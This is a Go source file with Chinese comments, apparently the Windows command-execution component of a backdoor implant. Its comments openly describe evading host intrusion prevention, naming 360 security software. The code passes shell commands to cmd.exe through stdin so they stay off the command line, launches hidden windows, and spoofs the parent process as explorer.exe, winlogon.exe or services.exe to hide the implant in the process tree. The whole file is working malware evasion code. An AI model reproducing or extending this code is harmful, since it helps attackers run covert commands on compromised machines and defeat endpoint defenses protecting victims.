//go:build windows

package main

// 命令/程序执行的 Windows 实现：尽量不把“危险命令行”暴露给 HIPS。
//
// 1) 0xA1 shell：不再用 `cmd.exe /C <command>`（整条命令在命令行里，360 的
//    进程创建行为检测可直接命中）。改为启动无参 `cmd.exe /Q /D`，把命令和
//    `exit` 写进 stdin；命令行只有 cmd.exe 本身。stdin 里先 `prompt <随机标记>`，
//    读回后再把标记剥掉。
// 2) 0xB2 execute：隐藏窗口 + CREATE_NO_WINDOW + 父进程伪造（explorer.exe），
//    让新进程在进程树/父链上不直接挂在后门宿主下。
//
// 进程快照（0xA2）与公共 Win32 入口已移到 proc_windows.go：优先 Nt 直接调用，
// 兜底 Toolhelp32，全程不拉 wmic/tasklist 子进程。

import (
	"context"
	"fmt"
	"os/exec"
	"strings"
	"sync"
	"syscall"
	"time"
	"unsafe"
)

const (
	createNoWindow       = 0x08000000
	processCreateProcess = 0x0080
	// Go 的 ParentProcess 实现会把 stdio 句柄 DuplicateHandle 进“父进程”，
	// 所以父进程句柄必须同时带 PROCESS_DUP_HANDLE，否则 CreateProcess 会
	// 以 Access is denied 失败、退化成普通启动。
	processDupHandle = 0x0040
)

// 父进程句柄只解析一次：伪造父进程用的句柄必须在子进程创建期间有效，
// 缓存住最省事（一个句柄的泄漏可以忽略）。
var (
	spoofOnce   sync.Once
	spoofHandle syscall.Handle
)

// spoofParent 找一个“看起来正常”的父进程句柄（explorer → winlogon → services）。
// 找不到就返回 0，调用方退化为普通 CreateProcess。
func spoofParent() syscall.Handle {
	spoofOnce.Do(func() {
		for _, name := range []string{"explorer.exe", "winlogon.exe", "services.exe"} {
			if h := findProcessHandle(name); h != 0 {
				spoofHandle = h
				return
			}
		}
	})
	return spoofHandle
}

func findProcessHandle(name string) syscall.Handle {
	snap, _, _ := spCreateSnapshot.Call(th32csSnapProcess, 0)
	if snap == ^uintptr(0) || snap == 0 {
		return 0
	}
	defer syscall.CloseHandle(syscall.Handle(snap))
	var pe processEntry32
	pe.Size = uint32(unsafe.Sizeof(pe))
	ok, _, _ := spProcess32First.Call(snap, uintptr(unsafe.Pointer(&pe)))
	for ok != 0 {
		if strings.EqualFold(syscall.UTF16ToString(pe.ExeFile[:]), name) {
			if h, err := syscall.OpenProcess(processCreateProcess|processDupHandle, false, pe.ProcessID); err == nil {
				return h
			}
		}
		ok, _, _ = spProcess32Next.Call(snap, uintptr(unsafe.Pointer(&pe)))
	}
	return 0
}

// spawnHidden 启动隐藏进程；父进程伪造失败（跨会话/权限不足）时自动退回普通启动。
func spawnHidden(ctx context.Context, path string, args []string, stdin string) ([]byte, error) {
	var lastErr error
	for attempt := 0; attempt < 2; attempt++ {
		cmd := exec.CommandContext(ctx, path, args...)
		hideChildCommand(cmd)
		if attempt == 0 {
			cmd.SysProcAttr.ParentProcess = spoofParent()
		}
		if stdin != "" {
			cmd.Stdin = strings.NewReader(stdin)
		}
		out, err := cmd.CombinedOutput()
		if err == nil {
			return out, nil
		}
		lastErr = err
		if attempt == 0 && cmd.SysProcAttr.ParentProcess != 0 && ctx.Err() == nil && isSpawnDenied(err) {
			continue
		}
		return out, err
	}
	return nil, lastErr
}

func isSpawnDenied(err error) bool {
	if err == nil {
		return false
	}
	s := err.Error()
	return strings.Contains(s, "Access is denied") || strings.Contains(s, "拒绝访问")
}

// runShellPlatform 用 stdin 送命令，命令行里只有 cmd.exe。
func runShellPlatform(ctx context.Context, command string) (string, error) {
	// 标记只用字母/数字：命令行里的 '>' 会被 cmd 当成重定向，prompt 会设置失败。
	marker := fmt.Sprintf("XT%08X", uint32(time.Now().UnixNano()))
	stdin := "prompt " + marker + "\r\n" + command + "\r\nexit\r\n"
	out, err := spawnHidden(ctx, "cmd.exe", []string{"/Q", "/D"}, stdin)
	text := strings.ReplaceAll(string(out), marker, "")
	text = strings.ReplaceAll(text, "\r\n", "\n")
	text = stripShellNoise(text)
	if ctx.Err() == context.DeadlineExceeded {
		return truncateOutput(text) + fmt.Sprintf("\n[执行超时：%s]", shellTimeout), fmt.Errorf("命令执行超时")
	}
	if err != nil {
		if exitErr, ok := err.(*exec.ExitError); ok {
			return truncateOutput(text) + fmt.Sprintf("\n[exit code: %d]", exitErr.ExitCode()), nil
		}
		return truncateOutput(text) + "\n[error: " + err.Error() + "]", err
	}
	return truncateOutput(text) + "\n[exit code: 0]", nil
}

// stripShellNoise 去掉交互式 cmd 自带的横幅与空行（in-stdin 方案的副作用）。
func stripShellNoise(text string) string {
	lines := strings.Split(text, "\n")
	out := make([]string, 0, len(lines))
	for _, ln := range lines {
		t := strings.TrimRight(ln, " \t")
		// cmd 的输出是 GBK，不能拿 UTF-8 中文字面量匹配；用 ASCII 片段。
		if strings.Contains(t, "Microsoft Windows") ||
			strings.Contains(t, "Microsoft Corporation") ||
			strings.Contains(t, "Copyright (C)") {
			continue
		}
		if isDrivePrompt(t) {
			continue
		}
		out = append(out, t)
	}
	// 去掉开头连续空行
	for len(out) > 0 && strings.TrimSpace(out[0]) == "" {
		out = out[1:]
	}
	return strings.Join(out, "\n")
}

// isDrivePrompt 判断一行是不是 cmd 的默认提示符（如 C:\Users\dev>）。
func isDrivePrompt(s string) bool {
	s = strings.TrimSpace(s)
	if len(s) < 4 || s[1] != ':' || s[2] != '\\' {
		return false
	}
	c := s[0]
	if !(c >= 'A' && c <= 'Z') && !(c >= 'a' && c <= 'z') {
		return false
	}
	return strings.HasSuffix(s, ">")
}

// runProgramPlatform 隐藏启动 + 伪造父进程。
func runProgramPlatform(ctx context.Context, path string, args []string) (string, error) {
	out, err := spawnHidden(ctx, path, args, "")
	text := strings.ReplaceAll(string(out), "\r\n", "\n")
	if ctx.Err() == context.DeadlineExceeded {
		return truncateOutput(text) + fmt.Sprintf("\n[执行超时：%s]", shellTimeout), fmt.Errorf("程序执行超时")
	}
	if err != nil {
		if exitErr, ok := err.(*exec.ExitError); ok {
			return truncateOutput(text) + fmt.Sprintf("\n[exit code: %d]", exitErr.ExitCode()), nil
		}
		return truncateOutput(text) + "\n[error: " + err.Error() + "]", err
	}
	return truncateOutput(text) + "\n[exit code: 0]", nil
}
